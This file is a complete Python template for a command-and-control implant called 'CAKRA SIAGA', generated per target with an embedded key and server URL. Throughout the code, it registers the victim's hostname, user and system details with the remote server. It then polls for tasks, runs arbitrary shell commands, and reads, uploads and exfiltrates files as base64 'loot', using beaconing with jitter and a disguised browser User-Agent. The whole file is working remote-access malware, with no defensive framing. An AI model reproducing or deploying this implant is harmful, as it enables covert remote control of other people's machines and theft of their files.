#!/usr/bin/env python3
"""CAKRA SIAGA C2 implant — generated artifact.

Cross-platform, stdlib-only. Registers with the CAKRA SIAGA C2 ingress, then
polls for tasks, executes them, and reports output/loot. Two operating modes:

  session : short poll, near-interactive tasking
  beacon  : long sleep with jitter, asynchronous tasking

This file is generated per-implant with an embedded plant key.
"""
import base64
import getpass
import hashlib
import json
import os
import platform
import random
import socket
import subprocess
import time
import urllib.error
import urllib.request

C2_URL = {{C2_URL}}
PLANT_KEY = {{PLANT_KEY}}
IMPLANT_NAME = {{NAME}}
MODE = {{MODE}}
SLEEP = {{SLEEP}}
JITTER = {{JITTER}}
TARGET_OS = {{OS}}
TARGET_ARCH = {{ARCH}}

MAX_OUTPUT = 64 * 1024
MAX_LOOT = 8 * 1024 * 1024
REQUEST_TIMEOUT = 30

HEADERS = {
    "X-Implant-Key": PLANT_KEY,
    "Content-Type": "application/json",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) GarudaAgent/1.0",
}


def _req(path, payload=None, method=None):
    url = C2_URL.rstrip("/") + path
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(
        url, data=data, headers=HEADERS,
        method=method or ("POST" if data is not None else "GET"),
    )
    with urllib.request.urlopen(req, timeout=REQUEST_TIMEOUT) as resp:
        raw = resp.read(MAX_LOOT)
    return json.loads(raw.decode("utf-8", "replace") or "{}")


def _info():
    try:
        hostname = socket.gethostname()
    except Exception:
        hostname = "unknown"
    try:
        username = getpass.getuser()
    except Exception:
        username = os.environ.get("USER") or os.environ.get("USERNAME") or "unknown"
    try:
        cwd = os.getcwd()
    except Exception:
        cwd = "?"
    return {
        "hostname": hostname,
        "username": username,
        "os": platform.system().lower(),
        "arch": platform.machine().lower(),
        "kernel": platform.release(),
        "python": platform.python_version(),
        "pid": os.getpid(),
        "cwd": cwd,
        "name": IMPLANT_NAME,
        "target_os": TARGET_OS,
        "target_arch": TARGET_ARCH,
    }


def _clip(text):
    if isinstance(text, bytes):
        text = text.decode("utf-8", "replace")
    text = text or ""
    if len(text) > MAX_OUTPUT:
        return text[:MAX_OUTPUT] + "\n...[truncated at 64 KiB]"
    return text


def _run_shell(command):
    try:
        p = subprocess.run(
            command, shell=True, capture_output=True, text=True,
            timeout=120, errors="replace",
        )
        out = p.stdout or ""
        if p.stderr:
            out += "\n[stderr]\n" + p.stderr
        out += "\n[exit %d]" % p.returncode
        return _clip(out), p.returncode == 0
    except subprocess.TimeoutExpired:
        return "[!] command timed out after 120s", False
    except Exception as e:
        return "[!] shell error: %s: %s" % (type(e).__name__, e), False


def _run_exec(argv):
    if not isinstance(argv, list) or not argv:
        return "[!] exec: argv kosong", False
    try:
        p = subprocess.run(
            [str(a) for a in argv], capture_output=True, text=True,
            timeout=120, errors="replace",
        )
        out = p.stdout or ""
        if p.stderr:
            out += "\n[stderr]\n" + p.stderr
        out += "\n[exit %d]" % p.returncode
        return _clip(out), p.returncode == 0
    except FileNotFoundError:
        return "[!] exec: binary tidak ditemukan: %s" % argv[0], False
    except Exception as e:
        return "[!] exec error: %s: %s" % (type(e).__name__, e), False


def _read_text(path):
    path = os.path.expanduser(str(path or ""))
    if not os.path.isfile(path):
        return "[!] bukan file: %s" % path, False
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            return _clip(f.read()), True
    except Exception as e:
        return "[!] cat: %s" % e, False


def _read_file(path):
    path = os.path.expanduser(str(path or ""))
    if not os.path.isfile(path):
        return "[!] bukan file: %s" % path, False, []
    size = os.path.getsize(path)
    if size > MAX_LOOT:
        return "[!] file terlalu besar: %d bytes (cap %d)" % (size, MAX_LOOT), False, []
    try:
        with open(path, "rb") as f:
            blob = f.read()
    except Exception as e:
        return "[!] download: %s" % e, False, []
    digest = hashlib.sha256(blob).hexdigest()
    name = os.path.basename(path) or "download.bin"
    loot = [{
        "kind": "file",
        "name": name,
        "content_b64": base64.b64encode(blob).decode("ascii"),
    }]
    return "[+] downloaded %s (%d bytes, sha256 %s)" % (path, size, digest), True, loot


def _write_file(path, content_b64):
    path = os.path.expanduser(str(path or ""))
    try:
        blob = base64.b64decode(content_b64 or "")
    except Exception as e:
        return "[!] upload: base64 invalid: %s" % e, False, []
    parent = os.path.dirname(path)
    try:
        if parent:
            os.makedirs(parent, exist_ok=True)
        with open(path, "wb") as f:
            f.write(blob)
    except Exception as e:
        return "[!] upload: %s" % e, False, []
    return "[+] wrote %s (%d bytes)" % (path, len(blob)), True, []


def _handle(task):
    kind = str(task.get("kind") or "").strip().lower()
    argv = task.get("argv") or {}
    if isinstance(argv, str):
        try:
            argv = json.loads(argv)
        except Exception:
            argv = {"command": argv}
    if not isinstance(argv, dict):
        argv = {"command": str(argv)}

    if kind == "shell":
        out, ok = _run_shell(str(argv.get("command", "")))
        return out, ok, []
    if kind in ("exec", "run"):
        out, ok = _run_exec(argv.get("argv") or [])
        return out, ok, []
    if kind == "ps":
        out, ok = _run_shell("tasklist" if os.name == "nt" else "ps aux")
        return out, ok, []
    if kind == "pwd":
        return os.getcwd(), True, []
    if kind == "whoami":
        return _info()["username"], True, []
    if kind == "ls":
        target = os.path.expanduser(str(argv.get("path") or "."))
        try:
            return "\n".join(sorted(os.listdir(target))), True, []
        except Exception as e:
            return "[!] ls: %s" % e, False, []
    if kind == "cat":
        out, ok = _read_text(argv.get("path", ""))
        return out, ok, []
    if kind == "download":
        return _read_file(argv.get("path", ""))
    if kind == "upload":
        return _write_file(argv.get("path", ""), argv.get("content_b64", ""))
    if kind == "sleep":
        return "sleep acknowledged", True, []
    return "[!] unknown task kind: %s" % kind, False, []


def _sleep():
    base = max(1, int(SLEEP))
    if MODE == "beacon" and JITTER:
        base = max(1, int(round(base + random.uniform(-JITTER, JITTER))))
    time.sleep(base)


def main():
    backoff = 5
    session_id = None
    while True:
        try:
            if session_id is None:
                reg = _req("/api/c2/register", _info())
                if not reg.get("ok"):
                    time.sleep(backoff)
                    backoff = min(backoff * 2, 120)
                    continue
                session_id = reg["sid"]
                backoff = 5

            poll = _req("/api/c2/poll?sid=%s" % session_id)
            if poll.get("kill"):
                return
            for task in poll.get("tasks", []):
                output, ok, loot = _handle(task)
                _req("/api/c2/result", {
                    "sid": session_id,
                    "task_id": task.get("id"),
                    "output": output,
                    "ok": bool(ok),
                    "loot": loot,
                })
            _sleep()
        except urllib.error.HTTPError as e:
            if e.code in (401, 403, 404):
                return
            time.sleep(backoff)
            backoff = min(backoff * 2, 120)
        except (urllib.error.URLError, ConnectionError, TimeoutError, OSError):
            time.sleep(backoff)
            backoff = min(backoff * 2, 120)
        except KeyboardInterrupt:
            return
        except Exception:
            time.sleep(backoff)
            backoff = min(backoff * 2, 120)


if __name__ == "__main__":
    main()
